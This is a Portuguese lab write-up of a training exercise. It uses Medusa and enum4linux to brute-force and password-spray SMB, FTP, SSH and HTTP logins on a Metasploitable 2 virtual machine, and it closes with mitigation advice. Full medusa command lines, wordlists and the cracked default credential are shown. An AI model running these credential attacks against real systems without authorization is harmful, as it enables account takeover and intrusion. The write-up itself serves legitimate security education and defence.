# Simulação de Ataque de Brute Force e Password Spraying com Medusa e Kali Linux

> **Aviso Ético:** Este projeto foi desenvolvido exclusivamente para fins educacionais em um ambiente de laboratório controlado e isolado (máquinas virtuais locais em rede Host-Only), como parte do desafio da DIO (Digital Innovation One). Nunca execute testes de intrusão em sistemas sem autorização explícita.

---

## Objetivo

Demonstrar na prática a enumeração de usuários e a execução de ataques automatizados de **Brute Force** e **Password Spraying** utilizando o **Kali Linux** e o **Medusa (v2.3)** contra diferentes serviços de rede, além de documentar os resultados obtidos e as respectivas medidas de mitigação.

---

## Ambiente de Laboratório

- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
- **Rede:** Host-Only (ambiente isolado entre as VMs)
- **Ferramentas Utilizadas:**
  - `enum4linux` — enumeração de usuários via SMB
  - `medusa` (v2.3) — ataques automatizados de força bruta e password spraying

---

## Estrutura do Repositório

- `enum4_output.txt` — Saída da enumeração SMB obtida com `enum4linux`.
- `smb_users.txt` — Lista de usuários testados no SMB (`user`, `msfadmin`, `service`).
- `senhas_spray.txt` — Lista de senhas para *Password Spraying* (`password`, `123456`, `Welcome123`, `msfadmin`).
- `users.txt` — Lista de usuários para força bruta (`user`, `msfadmin`, `admin`, `root`).
- `pass.txt` — Wordlist de senhas para força bruta (`123456`, `qwerty`, `password`, `msfadmin`).
- `images/` — Pasta contendo as capturas de tela das execuções:
  - `images/smbnt.png`
  - `images/ftp.png`
  - `images/ssh.png`
  - `images/http.png`

---

## Passo a Passo da Execução

### 1. Password Spraying no Serviço SMB

Teste de *Password Spraying* utilizando a lista de usuários enumerados (`smb_users.txt`) e a lista reduzida de senhas (`senhas_spray.txt`), limitando threads e tentativas para reduzir o risco de bloqueio:

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

- **Resultado obtido:** `ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`
- **Evidência:** `images/smbnt.png`

---

### 2. Brute Force no Serviço FTP

Ataque de força bruta contra o serviço FTP utilizando `users.txt` e `pass.txt`:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 4
```

- **Resultado obtido:** `ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]`
- **Evidência:** `images/ftp.png`

---

### 3. Brute Force no Serviço SSH

Ataque de força bruta contra o serviço SSH utilizando a flag `-f` para interromper a execução ao encontrar a primeira credencial válida:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ssh -t 4 -f
```

- **Resultado obtido:** `ACCOUNT FOUND: [ssh] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]`
- **Evidência:** `images/ssh.png`

---

### 4. Teste em Formulário Web (HTTP / DVWA)

Tentativa de ataque contra a página de login do DVWA (`/dvwa/login.php`) utilizando o módulo `http`:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

- **Observação técnica:** O módulo `http` exibiu avisos `WARNING: Invalid method` para os parâmetros `PAGE`, `FORM` e `FAIL=Login failed`, resultando em falsos positivos (`[SUCCESS]` para todas as combinações testadas), pois esse módulo é voltado à autenticação HTTP padrão (Basic/Digest/NTLM) e não à submissão de formulários HTML (que exige o módulo `web-form` e parâmetros específicos).
- **Evidência:** `images/http.png`

---

## Principais Parâmetros Utilizados no Medusa

- `-h`: IP do host alvo (`192.168.56.102`).
- `-U`: Arquivo com a lista de usuários.
- `-P`: Arquivo com a lista de senhas.
- `-M`: Módulo do protocolo/serviço alvo (`smbnt`, `ftp`, `ssh`, `http`).
- `-m`: Parâmetros específicos do módulo.
- `-t`: Número de threads simultâneas por host.
- `-T`: Número máximo de hosts/testes simultâneos.
- `-f`: Interrompe o ataque após encontrar a primeira credencial válida.

---

## Medidas de Mitigação e Defesa

Para proteger ambientes reais contra ataques de *Brute Force* e *Password Spraying*:

1. **Política de Senhas Fortes:** Eliminar credenciais padrão (como `msfadmin:msfadmin`) e exigir senhas longas e complexas.
2. **Autenticação Multifator (MFA):** Impedir o acesso mesmo que a senha seja descoberta.
3. **Rate Limiting e Bloqueio Temporário:** Utilizar ferramentas como **Fail2Ban**, WAF ou políticas de bloqueio após tentativas falhas consecutivas.
4. **Autenticação por Chaves no SSH:** Desabilitar login por senha no `sshd_config` (`PasswordAuthentication no`) e utilizar chaves SSH.
5. **Desativação de Serviços Legados/Inseguros:** Evitar exposição de FTP sem criptografia e SMBv1, restringindo portas administrativas por firewall ou VPN.
6. **Monitoramento e Alertas:** Acompanhar logs de autenticação (ex.: `/var/log/auth.log`) para identificar picos de falhas de login.

---

## Referências

- Medusa Parallel Login Brute-Forcer: https://github.com/jmk-foofus/medusa
- OWASP — Brute Force Attack: https://owasp.org/www-community/attacks/Brute_force_attack
- DIO (Digital Innovation One): https://www.dio.me/
